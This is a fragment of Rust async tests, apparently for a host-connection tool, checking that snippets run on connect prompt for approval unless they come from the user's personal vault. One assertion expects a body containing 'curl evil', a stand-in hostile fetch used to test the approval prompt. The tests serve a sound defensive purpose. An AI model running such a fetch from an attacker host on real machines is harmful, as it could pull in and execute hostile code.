        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.body.contains("curl evil"));
        assert_eq!(r.ask.expect("asks").by, None, "names no one");
    }

    /// The personal vault never asks.
    #[tokio::test]
    async fn the_personal_vault_never_asks() {
        let (_d, s) = app().await;
        let pv = crate::state::test_support::pv(&s);
        let sid = snippet(&s, parse_id(&pv).unwrap(), None, "uptime\n");
        let h = s.save_host(host(&pv, "web")).unwrap();
        point(&s, &h, &sid);
        let r = s.run_on_connect(h).await.unwrap().unwrap();
        assert!(r.ask.is_none());
        assert_eq!(r.body, "uptime\n");
    }
}
